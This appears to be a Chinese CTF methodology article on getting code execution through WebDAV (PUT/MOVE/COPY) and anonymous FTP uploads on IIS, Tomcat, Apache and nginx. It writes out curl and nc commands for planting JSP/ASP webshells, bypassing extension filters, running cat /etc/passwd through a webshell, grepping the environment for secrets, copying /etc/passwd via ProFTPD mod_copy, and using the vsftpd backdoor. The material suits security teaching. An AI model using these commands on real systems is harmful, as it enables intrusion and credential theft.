---
title: 'CTF Web - WebDAV/FTP 上传与执行'
categories: ["web"]
topics:
  - 'WebDAV 方法集（OPTIONS/PROPFIND/PUT/MOVE/COPY/LOCK）与状态码语义'
  - 'IIS/Tomcat/Apache/nginx 四类实现的默认放行差异'
  - '扩展名与路径规范化绕过（.jsp/、::$DATA、尾点、MOVE 改名）'
  - 'FTP 匿名写入、PASV 弹跳与 vsftpd/ProFTPD 已知缺陷'
  - 'Destination 头穿越、LOCK 令牌与 Overwrite 认证绕过'
  - '上传落点到解析执行的判定与验证'
signals:
  - 'OPTIONS 响应 Allow 含 PROPFIND/PUT/MOVE/COPY'
  - "'PROPFIND 返回 207 Multi-Status 且 body 为 DAV: 命名空间 XML'"
  - 'PUT 返回 201 Created 或 204 No Content'
  - '21 端口 banner 为 220 (vsFTPd 3.0.3) 或 220 ProFTPD Server'
  - 'FTP 匿名登录返回 230 Login successful，STOR 返回 150/226'
  - "'IIS 返回 Server: Microsoft-IIS/6.0 且 PROPFIND 存在'"
load_when: '目标出现上述信号、需要判断利用路线时加载本文'
---

# CTF Web - WebDAV/FTP 上传与执行

> **适用版本**：IIS 6.0/7.0–10.0（WebDAV 扩展）、Tomcat 7–9（DefaultServlet readonly）、Apache httpd 2.4 的 mod_dav、nginx 1.6+ 的 ngx_http_dav_module、vsftpd 2.3.4–3.0.5、ProFTPD 1.3.5
> **最后更新**：2026-12-13
> **覆盖**：WebDAV 方法语义、四类服务端实现差异、扩展名绕过、FTP 匿名写与弹跳、Destination 穿越、落点验证
> **参考**：RFC 4918、RFC 959、Apache mod_dav 文档、nginx dav 模块文档、vsftpd/ProFTPD 官方站

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这两个协议在 CTF 里通常是「已经给了你写文件的能力，但你没意识到」的场景：WebDAV 的 `PUT` 往往和上传表单并存，FTP 的匿名写往往和 web 根同目录。判定的第一步不是找漏洞，而是把「能写哪里」和「写进去会不会被解析」这两件事分开确认。

### 判读（看到 X 说明 Y）

- 看到 `OPTIONS /` 的 `Allow` 含 `PROPFIND, PUT, MOVE, COPY, MKCOL`，说明 WebDAV 已启用；只含 `GET,HEAD,POST` 说明只是普通静态站。
- 看到 `Allow` 里有 `PROPFIND` 但没有 `LOCK`，说明实现大概率是 nginx 的 `ngx_http_dav_module`（它不支持 LOCK/PROPFIND，若 PROPFIND 有响应则前面还有别的 DAV 实现）。
- 看到 `PROPFIND` 返回 `207 Multi-Status`、`Content-Type: application/xml; charset="utf-8"`、body 含 `<D:multistatus xmlns:D="DAV:">`，说明是标准 DAV 实现（IIS/Apache/SabreDAV）。
- 看到 `PUT` 返回 `201 Created`（新建）或 `204 No Content`（覆盖），说明写权限成立；返回 `405`/`501` 说明方法被禁或模块未装。
- 看到 `MKCOL` 返回 `201` 而 `PUT` 返回 `409 Conflict`，说明父集合不存在，需要先建目录。
- 看到 `MOVE` 返回 `412 Precondition Failed`，说明 `Overwrite: F` 且目标已存在，改 `Overwrite: T`。
- 看到 `423 Locked`，说明文件被 LOCK，需要带 `If: (<opaquelocktoken:...>)` 头或用 `UNLOCK`。
- 看到 IIS 的 `Server: Microsoft-IIS/6.0` 且 `PROPFIND` 可用，说明可以试 CVE-2017-7269（`ScStoragePathFromUrl` 溢出）。
- 看到 21 端口 `220 (vsFTPd 3.0.3)`，说明版本明确；`220 ProFTPD Server (Debian)` 则看是否开 `mod_copy`（`SITE CPFR` 有响应即开）。
- 看到 FTP `USER anonymous` 后 `230 Login successful`，且 `PWD` 落在 web 根或可写目录，说明匿名写是最短路径。
- 看到 `227 Entering Passive Mode (10,0,0,5,195,149)` 中的数据端口与 `PORT` 参数，说明 PASV 可用于内网端口探测/弹跳。

### 决策（看到 X → 下一步做什么）

- `OPTIONS` 放行 PUT → 先 `PUT` 一个 `.txt` 验证写权限，再试可执行扩展名，不要一上来传 `.jsp`。
- `PUT .jsp` 被 403 但 `.txt` 成功 → 用 `MOVE`/`COPY` 把 `.txt` 改成 `.jsp`，或在扩展名后加 `/`、`%20`、`;.txt`。
- 目标是 IIS 6.0 → 直接试 CVE-2017-7269 的 `PROPFIND` + 超长 `If` 头，比找上传点快。
- 目标是 Tomcat 且 `readonly=false` → `PUT /shell.jsp/`（尾斜杠）绕过 `readonly`，这是 CVE-2017-12615 的公开形态。
- FTP 匿名可写 → `STOR` 一个 `.php`/`.aspx` 到 web 根，再 `GET` 验证；不能执行则改 `SITE CPFR/CPTO` 把已有 webshell 复制进 web 根。
- 只有 FTP 无 web → 用 FTP 做「文件投递 + 日志投毒」或读取备份/配置，目标是拿凭据而不是拿 shell。
- 内网有 FTP 且允许 `PORT` → 用弹跳打内网 80/6379/3306，注意现代 vsftpd 默认 `port_promiscuous=NO` 会拒。

### 补测清单（按序执行，命中即止）

1. `curl -s -X OPTIONS -i https://target/`，记录 `Allow`、`DAV`、`Server`。
2. `curl -s -X PROPFIND -H 'Depth: 0' https://target/ -i | head -30`。
3. `curl -s -X PUT --data 'x' https://target/probe.txt -i | head -10`。
4. `curl -s -o /dev/null -w '%{http_code}\n' https://target/probe.txt`。
5. `curl -s -X MKCOL https://target/probe/ -i | head -5`。
6. `printf 'USER anonymous\r\nPASS x\r\nPWD\r\nQUIT\r\n' | nc -w3 target 21`。
7. `printf 'USER anonymous\r\nPASS x\r\nSTOR probe.txt\r\nQUIT\r\n' | nc -w3 target 21`，看 150/226。
8. `nmap -p21 --script ftp-anon target`。

## 核心知识点

### WebDAV 方法语义与状态码

- `OPTIONS`：返回 `Allow` 与 `DAV: 1,2` 头；`DAV: 1` 表示 class 1（基本 DAV），`2` 表示支持 LOCK。
- `PROPFIND`：读属性，`Depth: 0` 只读自身，`1` 读子项，`infinity` 递归（多数实现默认禁）；返回 207。
- `PROPPATCH`：写属性（`<D:set><D:prop>`），可写 `Win32FileAttributes` 等自定义属性，IIS 上曾被用来改文件属性。
- `PUT`：写文件；父集合不存在返回 409，已存在且 `Overwrite: F` 返回 412，成功 201/204。
- `MKCOL`：建集合；已存在返回 405，父不存在 409，成功 201。
- `COPY`/`MOVE`：`Destination` 头指定目标（绝对 URL 或绝对路径），`Overwrite: T/F`；跨主机 `Destination` 应被拒，实现差异是漏洞来源。
- `LOCK`/`UNLOCK`：`LOCK` 返回 `Lock-Token: <opaquelocktoken:uuid>`，后续写操作需 `If: (<token>)`；部分实现不校验令牌归属。
- `DELETE`：递归删除集合，无回收站；CTF 里用于清理痕迹。
- 状态码速查：`207` 成功（多状态）、`201` 已创建、`204` 无内容、`403` 权限拒、`405` 方法不允许、`409` 父集合缺失、`412` 前置条件失败、`423` 锁定、`507` 空间不足。

| 方法 | 最小请求头 | 典型成功码 | 常见拦截点 |
| --- | --- | --- | --- |
| PUT | Content-Length | 201/204 | 扩展名过滤、目录只读 |
| MKCOL | 无 | 201 | 父目录不存在 |
| MOVE | Destination | 201/204 | 跨目录权限、Overwrite |
| COPY | Destination | 201 | 源不可读 |
| PROPFIND | Depth | 207 | Depth: infinity 被禁 |
| LOCK | Timeout | 200 | 需要认证 |

### 四类服务端实现的默认差异

- IIS：WebDAV 是可选模块（`WebDAVModule`），装上后默认允许 `PUT`/`PROPFIND`；`requestFiltering` 会拦 `.config`，但 `.aspx`/`.asp` 的 PUT 是否被拦取决于 handler 与 `allowDoubleEscaping`。
- IIS 6.0：`PROPFIND` 的 `If:` 头进入 `ScStoragePathFromUrl` 时未做长度校验，超长 URL 触发栈溢出（CVE-2017-7269），`Server: Microsoft-IIS/6.0` 是直接判据。
- Tomcat：`DefaultServlet` 的 `readonly` 默认 `true`，配成 `false` 后允许 `PUT`/`DELETE`；CVE-2017-12615 的绕过形态是 `PUT /x.jsp/`（尾斜杠让 `readonly` 检查走不同分支）或 `/x.jsp%20`。
- Apache httpd：`mod_dav` + `<Location>` 的 `Dav On`，需要 `DavLockDB` 与目录写权限；`mod_dav` 会拒绝 `PUT` 到已存在的只读文件，但 `.htaccess` 与 `Options` 的组合常被忽略。
- nginx：`ngx_http_dav_module` 只支持 `PUT/DELETE/MKCOL/COPY/MOVE`，需要 `dav_methods` 显式列出，且要 `create_full_put_path on` 才能建中间目录；不支持 `PROPFIND`/`LOCK`。
- SabreDAV（PHP，Nextcloud/ownCloud 同源）：完整 DAV，`normalizePath` 会处理 `..`，但 `Destination` 头的 URL 解析与 `baseUri` 拼接是历史漏洞点。
- 其他：Caddy 的 `webdav` 模块、`wsgidav`（Python）、`rclone serve webdav`（Go），CTF 里常见于「自建文件服务」靶标。
- 版本判定：`OPTIONS` 的 `Allow` 顺序、`Server` 头、`X-Powered-By`、错误页风格四者组合，比单看 banner 可靠。

```bash
# 四类实现的快速区分
curl -s -X OPTIONS -i https://target/ | grep -iE '^(allow|dav|server):'
curl -s -X PROPFIND -H 'Depth: 0' https://target/ -i | head -5
curl -s -X LOCK -H 'Timeout: Second-600' https://target/x.txt -i | head -5
# nginx: PROPFIND 405/501；IIS: PROPFIND 207 + DAV: 1,2；Tomcat: Allow 含 PUT
```

### 扩展名与路径规范化绕过

- 尾斜杠：`PUT /shell.jsp/` 在 Tomcat 上被当作集合路径，`readonly` 校验绕过，落盘仍是 `shell.jsp`（CVE-2017-12615 公开形态）。
- 尾点/尾空格：Windows 会去掉文件名末尾的 `.` 与空格，`shell.jsp.`、`shell.jsp ` 落盘为 `shell.jsp`；Linux 不适用。
- NTFS 备用数据流：`shell.asp::$DATA` 在 IIS 6/7 上落盘为 `shell.asp`，扩展名过滤看到的是 `::$DATA` 后缀。
- 分号截断：`shell.asp;.jpg` 在 IIS 6 上按分号前解析为 ASP，扩展名检查看到 `.jpg`。
- 双扩展名：`shell.php.jpg` 是否执行取决于 Apache 的 `AddHandler` 与 `multiviews`，`Options +MultiViews` 时会按 `shell.php` 解析。
- 大小写与编码：`shell.PHP`、`shell.pHp5`、`%2e%2e%2f`、`..%5c` 在 Windows 上等价于 `../`。
- 路径穿越：`PUT /a/../../shell.jsp` 是否成功取决于服务端是否在写盘前 `realpath` 归一化；nginx 默认归一化，IIS 6 不归一化。
- `MOVE` 改名：先 `PUT` 一个白名单扩展名（`.txt`），再 `MOVE` 到 `.jsp`，绕过只校验 `PUT` 扩展名的 WAF。
- `COPY` 覆盖：`COPY` 已有 webshell 到目标目录，避免重新上传被拦。
- 空字节：`shell.jsp%00.txt` 在 PHP 5.3 以下截断，现代实现已修，仅作历史变体。

### WebDAV 认证与请求头绕过

- Basic 认证是常态，`WWW-Authenticate: Basic realm="..."`；realm 串可判实现（`WebDAV`/`Nextcloud`/`DAV`）。
- `Destination` 头接受绝对 URL，部分实现对 host 不校验，可让服务器向任意主机发起 `MOVE`/`COPY`（SSRF 变体）。
- `Destination` 中的 `..` 若在鉴权后才归一化，可写到目标目录之外；判据是 `MOVE` 返回 201 但目标路径不在当前集合。
- `If:` 头接受锁令牌，部分实现只校验格式不校验归属，随便给一个 `<opaquelocktoken:0000...>` 即可写被锁文件。
- `Overwrite: T` 覆盖已有文件；对 `web.config`/`.htaccess` 的覆盖是「写保护文件」的常见跳板。
- `Depth: infinity` 的 `PROPFIND` 在部分实现上是 DoS/信息泄露面（递归超大目录）。
- 认证绕过历史形态：路径大小写（`/Dav/`）、尾斜杠（`/dav//`）、`X-Forwarded-For: 127.0.0.1` 命中「仅内网可写」规则。
- 反向代理场景：nginx 把 `PUT` 转给后端时可能丢弃 `Destination`，导致 `MOVE` 失败但 `PUT` 成功，需按代理行为调整。

### FTP 协议要点与匿名写

- 控制连接 21，数据连接由 `PASV`（被动）或 `PORT`/`EPRT`（主动）建立；`PASV` 返回 `227 (h1,h2,h3,h4,p1,p2)`，端口 = `p1*256+p2`。
- 匿名登录：`USER anonymous` + 任意 `PASS`，成功返回 `230`；`ftp`/`anonymous` 都试。
- 写权限：`STOR <name>` 上传，`APPE` 追加，`RNFR`/`RNTO` 改名，`DELE` 删除，`MKD` 建目录；成功码 `150`（开始传输）+ `226`（完成）。
- 匿名可写的默认配置：vsftpd 的 `anon_upload_enable=YES`、`write_enable=YES`、`anon_mkdir_write_enable=YES`，且上传目录对 `ftp` 用户可写。
- 落点判定：`PWD` 与 web 根是否同一目录（`/var/www/html` vs `/srv/ftp`）；同目录才能「上传即可访问」。
- `PASV` 返回的 IP 与 `HOST` 命令设置的 IP 不一致时，可判断是否在 NAT/容器后；`EPSV` 只用端口，适合绕过 IP 校验。
- 主动模式弹跳：`PORT h1,h2,h3,h4,p1,p2` 让服务器连第三方，配合 `RETR`/`STOR` 做端口扫描与反弹；现代服务端 `port_promiscuous=NO` 会拒绝非客户端 IP。
- 已知缺陷：vsftpd 2.3.4 的 smiley 后门（用户名以 `:)` 结尾时在 6200 端口开 shell）、ProFTPD 1.3.5 的 `mod_copy`（`SITE CPFR`/`SITE CPTO` 任意文件复制）。
- 加密：`AUTH TLS` + `PROT P`，`FEAT` 可看支持项；明文抓包时注意 `USER`/`PASS` 与文件内容。
- 日志：`/var/log/vsftpd.log` 记录 `OK UPLOAD`，`xferlog` 记录传输；有 shell 时用来确认落地。

```bash
# 匿名登录 + 上传 + 验证
printf 'USER anonymous\r\nPASS x\r\nPWD\r\nTYPE I\r\nPASV\r\n' | nc -w3 target 21
curl -s --ftp-ssl -T shell.php ftp://target/upload/ --user anonymous:x -v 2>&1 | tail -5
# ProFTPD mod_copy：把已存在的文件复制进 web 根
printf 'SITE CPFR /etc/passwd\r\nSITE CPTO /var/www/html/p.txt\r\nQUIT\r\n' | nc -w3 target 21
```

## 攻击链与解题流程

### Step 1 判定协议与服务端实现

**目的**：确定是 WebDAV 还是 FTP、哪家实现，直接决定用哪个绕过表。
**命令**：
```bash
curl -s -X OPTIONS -i https://target/ | sed -n '1,12p'
curl -s -X PROPFIND -H 'Depth: 0' https://target/ -o propfind.xml -w '%{http_code}\n'
head -c 300 propfind.xml
nmap -sV -p 21,80,443,8080 --script ftp-anon,http-webdav-scan target
```
**失败分支**：`OPTIONS` 只有 `GET,HEAD` 时试 `/dav/`、`/webdav/`、`/remote.php/dav/` 子路径；`PROPFIND` 405 但 `PUT` 可用则是 nginx；21 端口关闭则跳过 FTP 分支。

### Step 2 确认写权限与落点

**目的**：在不触发拦截的前提下证明「能写」，并确定写到哪个目录才可访问。
**命令**：
```bash
curl -s -X PUT --data 'probe' https://target/probe.txt -i | head -3
curl -s -o /dev/null -w '%{http_code}\n' https://target/probe.txt
curl -s -X MKCOL https://target/up/ -i | head -3
curl -s -X PUT --data 'probe' https://target/up/p.txt -i | head -3
```
**失败分支**：`PUT` 403 时试 `/upload/`、`/files/`、`/images/`、`/tmp/` 等可写目录；`409` 说明父目录不存在，先 `MKCOL`；`501` 说明方法被禁，转 FTP 分支。

### Step 3 绕过扩展名过滤

**目的**：把「能写 txt」变成「能写可执行扩展名」。
**命令**：
```bash
# Tomcat 尾斜杠
curl -s -X PUT --data '<% out.print(1); %>' 'https://target/shell.jsp/' -i | head -3
# 先 txt 再 MOVE 改名
curl -s -X PUT --data '<% out.print(1); %>' https://target/s.txt
curl -s -X MOVE -H 'Destination: https://target/s.jsp' -H 'Overwrite: T' https://target/s.txt -i | head -3
# IIS 分号 / ADS
curl -s -X PUT --data '<% Response.Write(1) %>' 'https://target/s.asp;.jpg'
curl -s -X PUT --data '<% Response.Write(1) %>' 'https://target/s.asp::$DATA'
```
**失败分支**：全部 403 时试大小写（`.JSP`）、双写（`.jspx`）、`%2e` 编码；仍失败则说明有内容检查，改传「图片马 + 解析漏洞」或回到 FTP。

### Step 4 触发解析并拿执行

**目的**：确认落点被应用服务器解析，而不是被当静态文件下载。
**命令**：
```bash
curl -s https://target/s.jsp -i | head -8
curl -s https://target/s.jsp?cmd=id -o out.txt -w '%{http_code}\n'
curl -s https://target/s.asp -i | head -5
```
**失败分支**：返回源码说明未解析（改目录/改扩展名）；返回 404 说明落点不在 web 根（用 `PROPFIND` 找真实根）；返回 500 说明解析了但代码错（看错误页确认引擎版本）。

### Step 5 横向与证据固化

**目的**：从 webshell 扩到配置/凭据，或从 FTP 扩到内网，最后留下可复现路径。
**命令**：
```bash
curl -s 'https://target/s.jsp?cmd=cat%20/etc/passwd'
curl -s 'https://target/s.jsp?cmd=env' | grep -iE 'flag|secret|token'
# FTP 侧：读配置找 web 根与凭据
printf 'USER anonymous\r\nPASS x\r\nRETR /etc/vsftpd.conf\r\nQUIT\r\n' | nc -w3 target 21 > vsftpd.bin
strings vsftpd.bin | grep -iE 'anon_upload|local_root|write_enable'
```
**失败分支**：命令执行被禁用时用 JSP 的 `java.io` 直接读文件；FTP 无法读配置时用 `SITE CPFR` 复制到可下载目录；全失败则把落点当「存储型 XSS 托管」用，配合 bot 打管理端。

## 常见变体与绕过

- **Tomcat 尾斜杠**：`PUT /x.jsp/` 绕过 `readonly`；判据是 `PUT` 返回 201 且 `GET /x.jsp` 执行。
- **MOVE 改名**：先传白名单扩展名再改名；判据是 `PUT .txt` 201、`MOVE` 201、`GET .jsp` 执行。
- **IIS 分号截断**：`x.asp;.jpg`；判据是 `GET /x.asp;.jpg` 返回 ASP 输出而非 404。
- **NTFS ADS**：`x.asp::$DATA`；判据是 `GET /x.asp` 能取到内容。
- **Windows 尾点/尾空格**：`x.aspx.`、`x.aspx%20`；判据是 `GET /x.aspx` 命中。
- **大小写与多扩展名**：`.PHP`、`.phtml`、`.php5`；判据是 `GET` 返回解析结果而非源码。
- **Destination 穿越**：`MOVE` 的 `Destination` 带 `../`；判据是 201 且文件出现在集合外。
- **LOCK 令牌伪造**：`If: (<opaquelocktoken:0000...>)` 写被锁文件；判据是 423 变为 204。
- **FTP 匿名写**：`STOR x.php` 到 web 根；判据是 `150`/`226` 后 `GET` 命中。
- **FTP mod_copy**：`SITE CPFR`/`SITE CPTO` 复制任意可读文件；判据是 `SITE CPFR` 返回 350 而非 500。
- **vsftpd 2.3.4 后门**：用户名 `x:)` 触发 6200 端口 shell；判据是 `nc target 6200` 得到 `/bin/sh` 提示。
- **FTP 弹跳**：`PORT` 指向第三方；判据是服务器回 `200 PORT command successful` 且目标侧收到连接。

## 工具与脚本模板

- `curl -X OPTIONS -i`：读 `Allow`/`DAV`/`Server`，判定是否启用 DAV。
- `curl -X PROPFIND -H 'Depth: 1'`：列目录，`207` 为成功。
- `curl -X PUT --data-binary @f -H 'Content-Type: application/octet-stream'`：上传，`--data-binary` 避免换行被裁。
- `curl -X MOVE -H 'Destination: ...' -H 'Overwrite: T'`：改名绕过扩展名过滤。
- `davtest -url https://target -upload`：批量测 DAV 方法与可执行扩展名，CTF 里比手写脚本快。
- `cadaver https://target/dav/`：交互式 DAV 客户端，支持 `put`/`mkcol`/`move`。
- `nmap --script http-webdav-scan,ftp-anon -p80,443,21`：一次拿到 DAV 方法与匿名登录状态。
- `lftp -u anonymous,x ftp://target -e 'ls; put shell.php; bye'`：FTP 批量操作，`-e` 里可串多条命令。
- `hydra -L users.txt -P pass.txt ftp://target`：非匿名场景的 FTP 弱口令。
- `ncftp`/`curl ftp://`：单文件上传/下载，curl 支持 `--ftp-ssl`。
- `davfs2` 挂载：`mount -t davfs https://target/dav /mnt/x`，把 DAV 当本地盘批量操作。
- `rclone serve webdav --addr :8080 /tmp`：本地起一个 DAV 服务做对照实验。
- `whatweb -a 3 https://target`：识别 IIS/Tomcat/nginx 与 DAV 模块。

最小验证脚本（依赖 `requests`，只读探测 + 单文件写入验证）：

```python
import sys, requests
B = sys.argv[1].rstrip('/')
s = requests.Session(); s.verify = False
r = s.request('OPTIONS', B + '/', timeout=10)
print('allow', r.headers.get('Allow'), 'dav', r.headers.get('DAV'), 'server', r.headers.get('Server'))
r = s.request('PROPFIND', B + '/', headers={'Depth': '0'}, timeout=10)
print('propfind', r.status_code, 'multistatus' in r.text[:400])
r = s.put(B + '/probe.txt', data=b'probe', timeout=10)
print('put', r.status_code)
r = s.get(B + '/probe.txt', timeout=10)
print('get', r.status_code, r.text[:20])
r = s.request('MOVE', B + '/probe.txt', headers={'Destination': B + '/probe.jsp', 'Overwrite': 'T'}, timeout=10)
print('move', r.status_code)
r = s.get(B + '/probe.jsp', timeout=10)
print('jsp', r.status_code, r.text[:40])
r = s.delete(B + '/probe.jsp', timeout=10)
print('cleanup', r.status_code)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `PUT` 返回 201 但 GET 404 | 落点不在 web 根，或写入了虚拟目录外 | 用 `PROPFIND` 找集合根，按 `Server` 头猜 docroot |
| `MOVE` 412 | `Overwrite: F` 或目标已存在 | 改 `Overwrite: T`，或先 `DELETE` 目标 |
| `PUT .jsp` 403 但 `.txt` 200 | 扩展名黑名单 | 先传 `.txt` 再 `MOVE` 改名 |
| `PROPFIND` 405 | nginx dav 模块不支持该方法 | 只用 `PUT/DELETE/MKCOL/COPY/MOVE` |
| FTP `STOR` 返回 550 | 目录无写权限或 `write_enable=NO` | 换目录（`/upload`、`/tmp`），或确认匿名写开关 |
| 上传成功但访问是源码 | 目录未绑定解析器（`.php` 未配 handler） | 换可执行目录，或改 `.htaccess`（有写权限时） |
| `SITE CPFR` 返回 500 | ProFTPD 未加载 `mod_copy` | 改走匿名 `STOR` 或 `RETR` 读配置 |
| IIS 6 `PROPFIND` 500 | `If` 头格式不对或 URL 超长被过滤 | 按 CVE-2017-7269 的 PoC 精确构造，注意 `If: <http://...>` 格式 |

- 验证：`PUT` 后 `HEAD` 返回的 `Content-Length` 与上传字节数一致，才算写入成功；`201` 可能是空文件占位。
- 验证：`MOVE` 后原路径 404、新路径 200 且内容一致，才算改名成功；只看 `MOVE` 的状态码不够。
- 验证：webshell 执行返回预期输出（`id`/`whoami`），才算解析成功；返回源码说明只是「可读」，不是「可执行」。
- 验证：FTP 匿名写要 `STOR` 得到 `226 Transfer complete` 且 `SIZE`/`RETR` 能读回，才算真写盘。
- 验证：`SITE CPFR`/`CPTO` 要在目标路径 `RETR` 到相同内容，才算复制成功；`350` 只代表源文件存在。
- 验证：CVE-2017-7269 类溢出要以「目标进程崩溃/重启」或 shell 回连为证据，不能只看 500。

## 进阶方向

- IIS 7/8 的 `WebDAVModule` 与 `requestFiltering` 组合矩阵：逐个测 `.aspx`/`.config`/`.ashx` 的 PUT 可达性，产出「扩展名 × 配置」表。
- Tomcat 9 的 `readonly` 分支：对比 7.0.x/8.5.x/9.0.x 的 `DefaultServlet` 源码，确认尾斜杠绕过在哪些版本仍有效。
- nginx `dav_methods` + `create_full_put_path` 的边界：验证 `PUT /a/b/c.txt` 在中间目录不存在时的行为差异。
- SabreDAV 的 `Destination` 解析：构造绝对 URL 与相对路径混合，验证能否跨 `baseUri` 写入。
- vsftpd 的 `port_promiscuous` 与 `pasv_promiscuous`：在容器网络里验证弹跳的可达范围（同网段/跨网段）。
- ProFTPD `mod_copy` 的路径限制：验证 `SITE CPFR` 能否读 `/etc/shadow`（取决于运行用户），以及复制到 web 根的可行性。
- FTP 日志与取证：从 `xferlog`/`vsftpd.log` 还原攻击者 IP、上传文件名与时间线，做流量侧的检测规则。

## 参考来源

- RFC 4918（WebDAV 协议）：https://datatracker.ietf.org/doc/html/rfc4918 （访问于 2026-12-13）
- RFC 959（FTP 协议）：https://datatracker.ietf.org/doc/html/rfc959 （访问于 2026-12-13）
- Apache httpd mod_dav 文档：https://httpd.apache.org/docs/2.4/mod/mod_dav.html （访问于 2026-12-13）
- nginx ngx_http_dav_module 文档：https://nginx.org/en/docs/http/ngx_http_dav_module.html （访问于 2026-12-13）
- Microsoft IIS 官方文档：https://learn.microsoft.com/en-us/iis/ （访问于 2026-12-13）
- vsftpd 官方站：https://security.appspot.com/vsftpd.html （访问于 2026-12-13）
- ProFTPD 官方站：https://www.proftpd.org/ （访问于 2026-12-13）
- curl 命令行手册：https://curl.se/docs/manpage.html （访问于 2026-12-13）
